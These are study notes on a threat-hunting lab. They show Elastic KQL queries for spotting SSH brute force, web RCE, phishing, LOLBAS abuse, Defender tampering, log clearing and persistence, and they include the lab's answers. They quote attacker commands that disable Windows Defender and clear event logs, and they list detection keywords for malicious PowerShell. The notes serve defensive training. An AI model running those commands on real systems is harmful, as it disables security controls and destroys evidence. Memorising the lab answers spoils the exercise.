# L2 - 8.2. Threat Hunting: Foothold

### Task 1 - Introduction

Detecting, hunting, and stopping threat actors at the point of initial access requires proactive threat hunting, advanced analytics, and robust perimeter defenses.

- **Threat hunting** is the proactive, human-led search through networks to uncover hidden cyber threats that bypassed existing security controls.
- **Incident response** is the reactive process of containing, investigating, and remediating an active cyberattack to minimize damage and restore normal operations.

While **Threat Hunting** is the act of searching for hidden attackers, **IOCs** are the specific clues, fingerprints, and breadcrumbs high-tech investigators look for during that search. **Common Types of IOCs:** 

- **Network Indicators:** IP addresses of known malicious servers, unusual outbound traffic spikes, suspicious domain names, or unexpected port activity.
- **Host Indicators:** Unexpected changes to system registry keys, unfamiliar file names or paths, unauthorized user account creation, or rogue processes running in memory.
- **File/Data Indicators:** Specific cryptographic file hashes (like MD5 or SHA-256) matching known malware, unexpected file modification times, or unusual database read requests.

**Proactive vs. Reactive Security**

- **Proactive security** means actively searching for vulnerabilities, testing defenses, and hunting for hidden threats *before* an attacker can exploit them or cause damage (e.g., Threat Hunting, Vulnerability Scanning, Patching).
- **Reactive security** means responding to, containing, and cleaning up a cyber incident or alarm *after* a threat has already triggered an alert or breached the system (e.g., Incident Response, Malware Removal, Disaster Recovery).

The **Threat Intelligence Lifecycle** is a cyclical framework used by security teams to transform raw cybersecurity data into actionable insights for decision-making and defense.

![image.png](L2%20-%208%202%20Threat%20Hunting%20Foothold/image.png)

Intial access (ssh brute force, phishing) > Execution (ps payload, cmd, python) > Defence Evasion (disabling av) > Persistece (registry key, creating sch task) > C2 (attacker target - dns, http, google drive)

**MITRE-based threat hunting** is searching for attackers based on **how they behave** rather than the specific malware files or IP addresses they use.

- **Behavior-focused:** Uses the MITRE ATT&CK framework to target adversary **Tactics, Techniques, and Procedures (TTPs)**.
- **Hypothesis-driven:** You test specific scenarios (e.g., *"Is anyone trying to dump passwords from LSASS memory?"*).
- **Harder to evade:** Attackers can easily change file hashes and IPs, but changing their core techniques requires breaking their entire operational routine.

### Task 2 - Lab Setup

This room uses Elastic Stack as our threat hunting platform with three main indices, each containing different types of security data:

- **Filebeat:**  server logs, including Syslog, Linux, Apache and Auditd events from JUMPHOST and WEB01.
- **Winlogbeat:** Windows Event Logs and Sysmon events from WKSTN-1, WKSTN-2, and DC01.
- **Packetbeat:** Network traffic data including DNS queries, HTTP requests, and network connections from all hosts.

**Network Infrastructure and Assets:** Throughout this room, you will hunt for malicious activities across these assets. Each host plays a specific role in the network, and understanding their purpose helps you identify suspicious behaviour.

| Host | Operating System | Purpose |
| --- | --- | --- |
| JUMPHOST | Ubuntu 20.04 | Bastion server managing external access to the internal network. |
| WEB01 | Ubuntu 20.04 | External-facing web application of the organisation. |
| WKSTN-1 | Windows 10 | Employee workstation on the internal network. |
| WKSTN-2 | Windows 10 | Employee workstation on the internal network. |
| DC01 | Windows Server 2019 | Domain controller managing the internal network and user authentication. |

| **Beat** | **Primary Purpose** | **Common Data Collected** | **Typical Use Cases** |
| --- | --- | --- | --- |
| **filebeat-*** | Collects and forwards log files from servers and containers. | System logs (syslog, auth.log), web server logs (Nginx, Apache), application logs, Docker/Kubernetes container logs. | Monitoring application health, troubleshooting errors, auditing system access. |
| **packetbeat-*** | Captures live network traffic in real time without performance impact. | Network protocol activity (HTTP, DNS, MySQL, Postgres, TLS, ICMP), transaction latency, request/response headers. | Network performance monitoring (NPM), detecting slow database queries, security threat hunting. |
| **winlogbeat-*** | Ships Windows Event Logs directly to Elasticsearch or Logstash. | Security event logs (logins, privilege escalations), System, Application, PowerShell, and Active Directory events. | Windows endpoint security monitoring (SIEM), compliance auditing, detecting malware activity on Windows servers/workstations. |

### Task 3 - Tactic: Initial Access

The primary objective is to gain a foothold in the network, which can be achieved through various means:

- Social Engineering techniques such as phishing.
- Exploiting vulnerabilities through public-facing servers.
- Spraying credentials through exposed authentication endpoints.
- Executing commands through malicious flash drives.
- Installing cracked software with hidden malicious code.

All these techniques result in gaining either account access via valid credentials or machine access via remote code execution. In this task, we will hunt for three common initial access scenarios using Elastic Stack.

**1. Initial Access via Brute-Forcing SSH:** Use the `filebeat-*` index to hunt for brute-forcing attempts via SSH on the `jumphost` server on July 3, 2023. Brute-forcing attacks generate several failed authentication attempts before successfully retrieving valid credentials. To start hunting, use the Visualize Library from the left sidebar and create a visualisation table using Lens.

![Instructions to create a Lens visualization.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/5a69357f18ae726a6cb0f64b2372f13e.png)

Configure the table with the following:

- Set the timestamp to July 3.
- Set the index to filebeat.
- Set the Table Index (filebeat), Rows (source.ip and user.name), and Metrics (count).
- Use the KQL query:

```json
host.name: jumphost AND event.category: authentication AND system.auth.ssh.event: Failed
```

![Lens table of failed logon attempts via SSH.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/a7729d0aa83bae1e45489b4d8697432e.png)

The results show the count of failed login attempts on specific users and their sources. Notice that two IP addresses generated over 500 failed authentication events within the timeframe.

Find successful authentication attempts to verify if the brute-force attack was successful. Replace the KQL query with:

```json
host.name: jumphost AND event.category: authentication AND system.auth.ssh.event: Accepted AND source.ip: (167.71.198.43 OR 218.92.0.115)
```

This query focuses on the top 2 IP addresses where SSH authentication was **Accepted** using valid credentials.

![Lens table view of successful SSH authentication.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/0bc2a6d4be366ddd0bf59c7538e42f86.png)

The results confirm that the attacker from `167.71.198.43` successfully accessed the Jumphost server using the `dev` account. Following a threat hunter's mindset, the next step would be to identify commands issued by this user after successful authentication. 

**2. Initial Access via Remote Code Execution:** Use the `packetbeat-*` index to hunt for suspicious activity on the web application `web01` on July 3, 2023. Web application attacks typically start with enumeration attempts followed by exploitation of discovered vulnerabilities.

Create a visualisation table using Lens with the following configuration:

- Set the timestamp to July 3.
- Set the index to `packetbeat`.
- Use the KQL query:

```json
 host.name: web01 AND network.protocol: http AND destination.port: 80
```

Then, configure the table visualization on the right panel:

- Under the "Rows" section, add the first field:
    - Select function: `Top values`
    - Select field: `source.ip`
- Add a second row field:
    - Select function: `Top values`
    - Select field: `http.response.status_code`
- Under the "Metrics" section, select: `Count of records`
- The table displays source IPs and their HTTP response codes, helping identify enumeration attempts and exploitation activity.

![Lens table view of ingress HTTP traffic to web01.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/a8191b2574cc9f57739e3640bf86c8cb.png)

The results show a high count of `status code 404`, indicating directory enumeration attempts by `167.71.198.43`. The attacker is guessing valid endpoints, producing many "Page Not Found" results.

To better understand the attack, use the Discover tab with a focused query on status code 404:

```json
host.name: web01 AND network.protocol: http AND destination.port: 80 AND source.ip: 167.71.198.43 AND http.response.status_code: 404
```

Add the following fields as columns:

- query
- user_agent.original
- url.query

![All events related to the directory enumeration attack via the Discover console.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/b3aed47ec50e397bf656a2d7acc79a14.png)

The results show the attacker used **Gobuster** (inferred from the User Agent) to enumerate directories and focused on the `/gila` endpoint, indicating exploitation attempts on that application.

To identify successful access attempts, we now focus on status codes that indicate valid endpoints. Status code 200 represents successful responses, while 301 and 302 represent redirects. Together, these show where the attacker successfully accessed resources on the web server. Now replace the query to focus on successful responses (status codes 200, 301, and 302):

```json
host.name: web01 AND network.protocol: http AND destination.port: 80 AND source.ip: 167.71.198.43 AND http.response.status_code: (200 OR 301 OR 302)
```

Sort the timestamps in ascending order to view the sequence of attacks from earliest to latest.

![Events that may indicate a successful attack via the Discover console.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/00714db972dc460ddb8c99cfaff4d045.png)

The results show that after discovering the `/gila` endpoint, the attacker focused on accessing it. The attacker then used suspicious PHP code in the User-Agent field, using the `x` parameter to execute host commands via the system function. This confirms successful Remote Code Execution on the web server, exploiting a vulnerability in the Gila web application.

**3. Initial Access via Phishing Links and Attachments:** Use the `winlogbeat-*` index to hunt for indicators of malicious links and attachments being opened or downloaded from employee workstations on July 3, 2023. Phishing emails with malicious links or attachments are either downloaded or opened directly from the email client before execution.

We will hunt for two types of phishing indicators:

1. Files downloaded using a web browser.
2. Files opened from an email client.

**Files Downloaded Using Chrome**

Using the Discover tab, search for file creations (Sysmon Event ID 11) generated by chrome.exe:

```json
host.name: WKSTN-* AND process.name: chrome.exe AND winlog.event_id: 11
```

Add the following fields as columns:

- winlog.computer_name
- winlog.event_data.User
- file.path

![Files created by the Chrome process that may indicate a potential download attempt of a malicious attachment.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/297abb4fdb610a0edc133d9b28ee8318.png)

**Note:** Ignore .tmp files created by Chrome. By default, chrome.exe creates temporary files when downloading.

The results show unusual files downloaded by users on their respective workstations:

| **User** | **Workstation** | **Files Downloaded** |
| --- | --- | --- |
| THREATHUNTING\clifford.miller | WKSTN-1.threathunting.thm | C:\Users\clifford.miller\Downloads\chrome.exe
C:\Users\clifford.miller\Downloads\microsoft.hta |
| THREATHUNTING\bill.hawkins | WKSTN-2.threathunting.thm | C:\Users\bill.hawkins\Downloads\update.exe |

These files will be investigated further in subsequent tasks. Following a threat hunter's mindset, the next step is to identify potential child processes spawned or network connections made by these suspicious files.

Files Opened Using Outlook: 

For an alternative hunting method, search for files opened using an Outlook client:

```json
host.name: WKSTN-* AND process.name: OUTLOOK.EXE AND winlog.event_id: 11
```

![Files created by the Outlook process that may indicate an attempt to open an attachment.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/7fda4f67be441f5a45766fc66c484725.png)

An attachment named **Update.zip** was opened and temporarily stored in the `\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\` directory.

To confirm the zip file's contents, use the following query:

```json
host.name: WKSTN-* AND *Update.zip*
```

![Events related to the malicious zip file.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/1a26656dcda0a590b7bd0fd1be0f5c6a.png)

The results confirm that an LNK (shortcut) file exists within the archive. A .lnk file archived to zip is a typical malware attachment used by threat actors. To identify the process spawned by this shortcut file, click the dropdown of one of the update.lnk events and view the surrounding documents. (A `.lnk` file is a Windows Shortcut file that acts as a pointer to launch a program, open a file, or access a folder stored elsewhere on your system.)

**Note:** Its recommended to add the `process.executable` field as a column as well before viewing the surrounding docs as shown in the screenshot below.

![View surrounding documents button to see events around the creation of the malicious zip file.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/218ec87deb70ed7bb0ba985f51a05a9c.png)

On the Surrounding Documents page, filter events to focus on `WKSTN-2.threathunting.thm` and modify the count of newer documents to see subsequent events generated.

![Events generated around the creation of the malicious zip file.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/f09e1ada7dca3913d1dd067d0304694c.png)

**Answer the questions below**

> What is the attacker's successful authentication timestamp on the Jumphost server?
> 

Jul 3, 2023 @ 14:14:09.000

Create SSH-Brute-Force Queries:

```json
[host.name](http://host.name/): jumphost AND event.category: authentication AND system.auth.ssh.event:Failed
```

Then go to **Visualizations** and select `agent.hostname`, `event.category`, `system.auth.ssh.event`, `source.ip`, and the **Count** metric.

![image.png](L2%20-%208%202%20Threat%20Hunting%20Foothold/image%201.png)

Go to the **Discover** tab and search for `Accepted`

![image.png](L2%20-%208%202%20Threat%20Hunting%20Foothold/image%202.png)

> What is the name of the PHP file accessed by the attacker via the cat command after gaining successful code execution on web01?
> 

config.php

We need to focus on web server logs using Packetbeat data where the network protocol is HTTP.

```json
[host.name](http://host.name/): web01 AND network.protocol: http AND destination.port: 80 AND source.ip: 167.71.198.43 AND http.response.status_code : (200 OR 301 OR 302)
```

Check for any execution of the `cat` command.

![image.png](L2%20-%208%202%20Threat%20Hunting%20Foothold/image%203.png)

> What is the name of the unusual process executed within the timeframe of update.lnk execution on WKSTN-2?
> 

powershell.exe

Select the `winlogbeat-*` data view to analyze process events.

```yaml
[host.name](http://host.name/): "WKSTN-2.threathunting.thm" AND *Update.zip*
```

![image.png](L2%20-%208%202%20Threat%20Hunting%20Foothold/image%204.png)

Expand the latest alert and click **View surrounding documents**.

![image.png](L2%20-%208%202%20Threat%20Hunting%20Foothold/image%205.png)

After the execution of the ZIP file, it spawned `powershell.exe`.

### Task 4 - Tactic: Execution

The [Execution Tactic (TA0002)(opens in new tab)](https://attack.mitre.org/tactics/TA0002/) refers to adversaries' techniques to execute or run their malicious code in conjunction with initial access. This stage enables attackers to run commands remotely and continue their attack chain. Common execution methods include:

- **Execution through command-line tools:** Using built-in commands through `powershell.exe` and `cmd.exe` to download and execute staged payloads.
- **Execution through built-in system tools:** Using binaries like `certutil.exe` or `bitsadmin.exe` for downloading remote payloads and `rundll32.exe` to run them. These are known as [Living-off-the-land Binaries (LOLBAS)(opens in new tab)](https://lolbas-project.github.io/).
- **Execution through scripting/programming tools:** Using built-in functionalities of tools like Python's `os.system()` or PHP's `exec()`.

These techniques typically download staged payloads. Attackers use a reduced-footprint approach with smaller, more discreet payloads to evade detection in early attack stages and increase their chances of bypassing network defences and security protocols. The common element across all execution techniques is running malicious commands through pre-existing tools already installed on the victim machine. In this task, we will hunt for three common execution scenarios using Elastic Stack.

**1. Execution via Command-Line Tools:** System administrators typically use command-line tools for legitimate configuration tasks, but threat actors commonly abuse them to execute malicious commands and control compromised hosts. We will use the `winlogbeat-*` index to hunt for executions of built-in Windows command-line tools (PowerShell and Command Prompt) from employee workstations on July 3, 2023. Using the Discover tab, search for process creations (Sysmon Event ID 1) generated by powershell.exe and cmd.exe:

```json
host.name: WKSTN-* AND winlog.event_id: 1 AND process.name: (cmd.exe OR powershell.exe)
```

Add the following fields as columns:

- winlog.computer_name
- user.name
- process.parent.command_line
- process.command_line

![Process creation events related to PowerShell and CMD.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/631c0880041b3ab9ec0da41d7796b623.png)

Out of 104 results, numerous unusual commands are observed. One notable example is `cmd.exe` being executed by `C:\Windows\Temp\installer.exe`. This is significant because the parent process is located in `C:\Windows\Temp`, a typical folder threat actors use to store malicious payloads.

An alternative way to hunt unusual PowerShell execution is through PowerShell Script Block Logging events. Use the following query:

```json
host.name: WKSTN-* AND winlog.event_id: 4104
```

Add the following fields as columns:

- winlog.computer_name
- winlog.user.name
- powershell.file.script_block_text

![Filtering noise to view more significant events generated by PowerShell.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/cef30beb16d98882921b030f944ac497.png)

Script Block Logging generates many events. Reduce noise by filtering out benign events like "Set-StrictMode" by clicking the minus button. These events are continuously repeated and do not indicate suspicious activity. Filtering them reveals more significant events.

![Suspicious execution via PowerShell.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/0ce3b95d0e5cad597a1f6176fd2f1a68.png)

After filtering, results reduce to 489 hits. Scrolling through the executed PowerShell scripts, **Invoke-Empire** (signature of Empire C2 agent) is observed on WKSTN-1, indicating malicious PowerShell activity.

PowerShell Hunting Indicators: Known strings used in PowerShell can help identify malicious activity:

- invoke / invoke-expression / iex
- enc / -encoded
- noprofile / -nop
- bypass
- c / -command
- executionpolicy / -ep
- WebRequest
- Download

**Note:** When these strings appear in logs, validate the events carefully. Some strings might be used by legitimate processes or system administrator activities.

**2. Execution via Built-in System Tools:** Besides PowerShell and Command Prompt, threat actors abuse other built-in binaries known as [Living Off The Land Binaries (LOLBAS)(opens in new tab)](https://lolbas-project.github.io/) to execute malicious commands. We will use the `winlogbeat-*` index to hunt for executions of built-in Windows binaries on July 3, 2023.

Using the Discover tab, hunt for process creation (Event ID 1) and network connection (Event ID 3) events involving commonly abused tools (Certutil, Mshta, and Regsvr32):

```json
host.name: WKSTN-* AND winlog.event_id: (1 OR 3) AND (process.name: (mshta.exe OR certutil.exe OR regsvr32.exe) OR process.parent.name: (mshta.exe OR certutil.exe OR regsvr32.exe))
```

**Note:** The query includes `process.parent.name` to capture all child processes spawned by these LOLBAS tools. (Lolbas: It refers to legitimate, built-in operating system tools (primarily in Windows) that cybercriminals and red teams abuse to perform malicious actions. Rather than downloading obvious malware files that antivirus programs easily flag, attackers use these pre-installed administrative tools to blend in with normal system activity.)

Add the following fields as columns:

- winlog.computer_name
- user.name
- process.parent.command_line
- process.name
- process.command_line
- destination.ip

![Result of the query used to hunt LOLBAS activity.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/3362c4f8f3a5ac6851c1b149daf71934.png)

All three binaries show suspicious usage:

- **Certutil** was used to download a binary (installer.exe) stored in `C:\Windows\Temp`. This binary was also discovered in the previous command-line tools investigation.
- **Regsvr32** accessed a remote file (teams.sct) and spawned suspicious encoded PowerShell commands.
- **Mshta** spawned suspicious encoded PowerShell commands.

Following a threat hunter's mindset, the next investigation step would be correlating subsequent events after LOLBAS usage, such as getting the process ID of spawned child processes or decoding encoded PowerShell commands. However, that deeper analysis belongs to the other tactics. For now, let's continue hunting other execution techniques.

**3. Execution via Scripting and Programming Tools:** While scripting tools are typically benign, threat actors abuse their functionalities to execute malicious code. We will use the `winlogbeat-*` index to hunt for suspicious usage of scripting and programming tools from employee workstations on July 3, 2023. Using the Discover tab, hunt for process creation (Event ID 1) and network connection (Event ID 3) events involving Python, PHP, and NodeJS:

```json
host.name: WKSTN-* AND winlog.event_id: (1 OR 3) AND (process.name: (*python* OR *php* OR *nodejs*) OR process.parent.name: (*python* OR *php* OR *nodejs*))
```

Add the following fields as columns:

- winlog.computer_name
- user.name
- process.parent.command_line
- process.name
- process.command_line
- destination.ip
- destination.port

![Events generated by processes related to scripting or programming tools.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/6c02f3410b791abad780a580f9dcb2c4.png)

Python shows two notable activities:

- Spawning a child cmd.exe process.
- Initiating a network connection to 167[.]71[.]198[.]43:8080.

To extend the investigation, get the process ID of the cmd.exe process spawned by Python by clicking the dropdown on the log indicating Python created cmd.exe.

![Process ID of the suspicious Python process.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/2c4d7093787c257bbb4bea5ba88a42b0.png)

Using the process PID, search for all processes spawned by this cmd.exe instance:

```json
host.name: WKSTN-* AND winlog.event_id: (1 OR 3) AND process.parent.pid: 1832
```

![Correlated events based on the discovered process ID of unusual python process.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/2593b99702322aa3a0a5566fa5d56d87.png)

The cmd.exe process spawned by Python generated child processes, indicating that `dev.py` is a Python reverse shell script allowing attackers to execute remote commands via cmd.exe. Further investigation would involve correlating subsequent events and understanding how the script was placed on the compromised machine.

**Answer the questions below**

> Tracing back the cmd and PowerShell child processes spawned by installer.exe, what is the first command executed via cmd?
> 

whoami /priv

We need to check process execution on the host using the `winlogbeat-*` data view.

```json
[host.name](http://host.name/): WKSTN-* AND [process.name](http://process.name/): (cmd.exe OR powershell.exe) AND winlog.event_id: 1
```

![image.png](L2%20-%208%202%20Threat%20Hunting%20Foothold/image%206.png)

> Using the process ID of the PowerShell process spawned by mshta.exe, what is the destination IP of the network connections made by this process?
> 

167.71.198.43

```json
[host.name](http://host.name/): WKSTN-* AND [process.parent.name](http://process.parent.name/): mshta.exe AND winlog.event_id: ( 1 OR 3)
```

extend alert, get process.pid: 7,728

![image.png](L2%20-%208%202%20Threat%20Hunting%20Foothold/image%207.png)

> Following the cmd.exe process spawned by Python, what is the command-line value of the net.exe process?
> 

net users

```yaml
[host.name](http://host.name/): WKSTN-* AND winlog.event_id: 1 AND [process.parent.name](http://process.parent.name/): *python*
```

![image.png](L2%20-%208%202%20Threat%20Hunting%20Foothold/image%208.png)

expand the alert: 

![image.png](L2%20-%208%202%20Threat%20Hunting%20Foothold/image%209.png)

We observed that execution occurred following a `cmd.exe` command; the corresponding search query is provided below:

```json
[host.name](http://host.name/): WKSTN-* AND [process.parent.name](http://process.parent.name/): cmd.exe
```

![image.png](L2%20-%208%202%20Threat%20Hunting%20Foothold/image%2010.png)

### Task 5 - Tactic: Defence Empairment

The [Defense Impairment Tactic (TA0112)(opens in new tab)](https://attack.mitre.org/tactics/TA0112/) comprises strategies that adversaries employ to disable, disrupt, or destroy security defenses and tools that are deployed to prevent or detect malicious activity. This is often achieved by disabling antivirus software, removing detection signatures, or deleting evidence logs. Common defense impairment methods include:

- **Disabling security software:** Disabling Windows Defender via the command line or reverting updated detection signatures.
- **Deleting logs:** Deleting all existing Windows Event Logs inside the compromised machine to remove evidence of compromise.
- **Removing indicators:** Clearing event logs, command history, and other forensic artifacts that could reveal the attack.
- **Executing known bypasses:** Using known vulnerabilities or modifying host configurations to bypass security controls.

These defense impairment techniques are typically combined with other tactics to enable attackers to operate without detection. The common element across all defense impairment techniques is the degradation or destruction of security controls and evidence. In this task, we will hunt for three common defense impairment scenarios using Elastic Stack. Note that process injection (scenario 3) also relates to the Stealth tactic, but is included here as it represents an evasion method attackers use against security controls.

**1. Disabling Security Software:** Most organisations deploy numerous security software solutions to prevent threat actors from compromising their networks. However, threat actors employ various techniques to bypass these controls and disable them to avoid limiting their attack vectors. We will use the `winlogbeat-*` index to hunt for attempts to disable security software, such as Windows Defender, from employee workstations on July 3, 2023.

We will focus on known commands used to disable Windows Defender. Use the following KQL query to hunt events indicating attempts to disable the running host antivirus:

```json
host.name: WKSTN-* AND (*DisableRealtimeMonitoring* OR *RemoveDefinitions*)
```

This query targets two key indicators:

- `DisableRealtimeMonitoring` - Commonly used with PowerShell's `Set-MpPreference` to disable real-time monitoring.
- `RemoveDefinitions` - Commonly used with `MpCmdRun.exe` to remove all existing signatures of Windows Defender.

Add the following fields as columns:

- winlog.computer_name
- user.name
- process.parent.command_line
- process.name
- process.command_line

![Events that may indicate a potentially suspicious attempt to disable security controls.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/3b429919f44e0d05a028d2d8f0494b66.png)

Both indicators appear on `WKSTN-1`, indicating a malicious actor attempted to disable Windows Defender's detection capability. The executions correlate with malicious activities from the Execution task:

- `Set-MpPreference` was executed by `installer.exe`, previously identified as malicious.

![Parent process of the unusual attempt to disable the real-time detection of Windows Defender.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/7b55f8667f9c8380f5740a73d1eac00f.png)

- `MpCmdRun.exe -RemoveDefinitions` was executed by cmd.exe with PID 1832, correlating to the Command Prompt spawned by Python.

![Parent process of the unusual attempt to remove the signatures of Windows Defender.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/ab2f4b9401128d4514219435413908bb.png)

**2. Log Deletion Attempts:** Event logs are highly significant as they provide visibility for investigating suspicious events and developing alerts. There is no legitimate reason to delete these logs, making log deletion attempts a strong indicator of malicious activity. We will use the `winlogbeat-*` index to hunt for log deletion attempts from employee workstations on July 3, 2023.

The simplest way to detect Windows Event Log deletion is via Event ID 1102, which is always generated when a user attempts to delete Windows Logs.

**First, select the following fields from the Available Fields panel:**

- winlog.computer_name
- user.name
- process.name
- process.command_line

**Then, use the following KQL query:**

```json
host.name: WKSTN-* AND winlog.event_id: 1102
```

![Event/s showing potential log deletion attempt.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/26861fe6321548ab27e331bceff2cf22.png)

The results show Windows Event Logs were cleared on `WKSTN-1`. To identify the log source that was removed and the command used, use `View surrounding documents` to see related events.

![View surrounding documents showing process details of the log deletion attempt.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/d3c00e23c222926cf23500c24b5918bc.png)

**3. Execution through Process Injection:** Process injection is a prominent technique malware developers use to execute malicious shellcode while evading security defences. We will use the `winlogbeat-*` index to hunt for potential process injection from employee workstations on July 3, 2023. We will use Sysmon's Event ID 8 (CreateRemoteThread), which detects when a process creates a thread in another process.

First, select the following fields from the Available Fields panel:

- winlog.computer_name
- process.executable
- winlog.event_data.SourceUser
- winlog.event_data.TargetImage

Then, use the following KQL query to hunt this behaviour:

```json
host.name: WKSTN-* AND winlog.event_id: 8
```

![Potential process injection event showing chrome.exe creating a remote thread.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/77c25bbb863bb5d22963735b6ae2ec70.png)

The entry `C:\Users\clifford.miller\Downloads\chrome.exe` created a new thread on `explorer.exe`, which is a typical target process for process injection. Most entries are executed by a SYSTEM account, except for chrome.exe, which is run by Clifford Miller's account. This anomaly indicates suspicious activity that warrants further investigation through event correlation and tracing how the malicious chrome.exe binary reached the compromised host.

Answer the questions below

> What is the PID of the cmd.exe process that executed powershell Set-MpPreference -DisableRealtimeMonitoring $true?
> 

428

```yaml
[host.name](http://host.name/): WKSTN-* AND *DisableRealtimeMonitoring
```

`installer.exe` runs via a Python (`.py`) script to disable Real-Time Monitoring. Expand the alert and verify `process.pid`

![image.png](L2%20-%208%202%20Threat%20Hunting%20Foothold/image%2011.png)

> What is the PowerShell command-line argument used to clear the event logs of WKSTN-1?
> 

Clear-EventLog -LogName Security

![image.png](L2%20-%208%202%20Threat%20Hunting%20Foothold/image%2012.png)

click view surrounding documents

![image.png](L2%20-%208%202%20Threat%20Hunting%20Foothold/image%2013.png)

> What is the process PID of chrome.exe's target for process injection?
> 

4240

```json
[host.name](http://host.name/): WKSTN-*  AND winlog.event_id: 8
```

![image.png](L2%20-%208%202%20Threat%20Hunting%20Foothold/image%2014.png)

![image.png](L2%20-%208%202%20Threat%20Hunting%20Foothold/image%2015.png)

### Task 6 - Tactic: Persistence

The [Persistence Tactic (TA0003)(opens in new tab)](https://attack.mitre.org/tactics/TA0003/) describes adversaries' techniques to maintain access to a compromised network over an extended period, often covertly. This allows adversaries to retain control over their foothold even if the system restarts or the user logs out. Common persistence methods include:

- **Modification of registry keys:** Using `reg.exe` to modify registry keys related to system boot-up, such as Run or RunOnce keys.
- **Installation of auto-start scripts:** Creation of scheduled tasks (via `schtasks.exe`) to regularly update and execute implanted malware.
- **Creation of additional accounts:** Using `net.exe` to create new users and add them to the local administrators' group.

These persistence methods are typically executed immediately after the initial successful execution. This post-execution deployment ensures the attacker maintains a consistent presence within the compromised network, making the attack more difficult to detect and remove. The common element across all persistence techniques is modifying the system configuration inside the victim machine and abusing built-in functionalities to maintain continued access. In this task, we will hunt for two common persistence scenarios using Elastic Stack.

**1. Scheduled Task Creation:** 

Scheduled tasks are commonly used to automate commands and scripts to execute based on schedules or triggers. However, threat actors abuse this functionality to automate their malicious commands to run regularly. We will use the `winlogbeat-*` index to hunt for scheduled task creation attempts from employee workstations on July 3, 2023.

If Windows Advanced Audit Policy is properly configured, we can use Event ID 4698 (Scheduled Task Creation). Otherwise, we can hunt commands related to scheduled tasks using keywords `schtasks` and `Register-ScheduledTask` (PowerShell). Use the following KQL query:

```json
host.name: WKSTN-* AND (winlog.event_id: 4698 OR (*schtasks* OR *Register-ScheduledTask*))
```

Add the following fields as columns:

- winlog.computer_name
- user.name
- process.command_line
- winlog.event_id
- winlog.event_data.TaskName

**Note:** The `winlog.event_id` field is included as a column since query results may contain different event IDs.

![Scheduled task creation events.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/f54feaacae03235fa8b201fd733bce2d.png)

Some scheduled tasks appear benign (OneDrive Reporting/Standalone Task). However, an unusual task named "Windows Update" executes a PowerShell command scheduled every minute. This task is suspicious because previous investigations identified `www[.]oneedirve[.]xyz` as a malicious domain, confirming the suspicion on this newly-created scheduled task.

**2. Registry Key Modification:** The Windows registry is a database of settings and configurations used by the operating system. Threat actors abuse these settings to hijack the normal OS flow or store staged payloads for subsequent use. We will use the `winlogbeat-*` index to hunt for unusual registry modifications indicating malicious persistence on July 3, 2023. Registry modification monitoring generates many events. A basic query produces overwhelming results:

```json
host.name: WKSTN-* AND winlog.event_id: 13 AND winlog.channel: Microsoft-Windows-Sysmon/Operational
```

Add the following fields as columns:

- winlog.computer_name
- winlog.event_data.User
- process.name
- registry.value
- registry.path

![Registry modification events.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/28eb9be84eae54f82b6782841d7337fa.png)

As shown, this query generates 1481 results. To reduce noise, focus on known registry keys abused by threat actors:

- `Software\Microsoft\Windows\CurrentVersion\Explorer\Shell` (User Shell Folders)
- `Software\Microsoft\Windows\CurrentVersion\Run` (RunOnce)

Use this refined query to achieve better results:

```json
host.name: WKSTN-* AND winlog.event_id: 13 AND winlog.channel: Microsoft-Windows-Sysmon/Operational AND registry.path: (*CurrentVersion\\Run* OR *CurrentVersion\\Explorer\\User* OR *CurrentVersion\\Explorer\\Shell*)
```

Add the following fields as columns:

- winlog.computer_name
- winlog.event_data.User
- process.name
- registry.path
- winlog.event_data.Details

![Registry modification events focused on Autoruns registry keys.](https://cdn-images.tryhackme.com/user-uploads/5dbea226085ab6182a2ee0f7/room-content/4ac7d3fa1402bafe019e15c403bdcc34.png)

One entry stands out as highly suspicious:

- **Registry Path:** `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnceEx\0001\Depend\1`
- **Registry Data:** `C:\Windows\Temp\installer.exe`

This entry indicates that `C:\Windows\Temp\installer.exe` will execute on machine startup. This is the suspicious binary identified in previous investigations.

Registry modifications can also be hunted by filtering on the process that made the modification. This approach finds notable changes based on the executing process. Use the following query to hunt registry modifications via `reg.exe` or `powershell.exe`:

```json
host.name: WKSTN-* AND winlog.event_id: 13 AND winlog.channel: Microsoft-Windows-Sysmon/Operational AND process.name: (reg.exe OR powershell.exe)
```

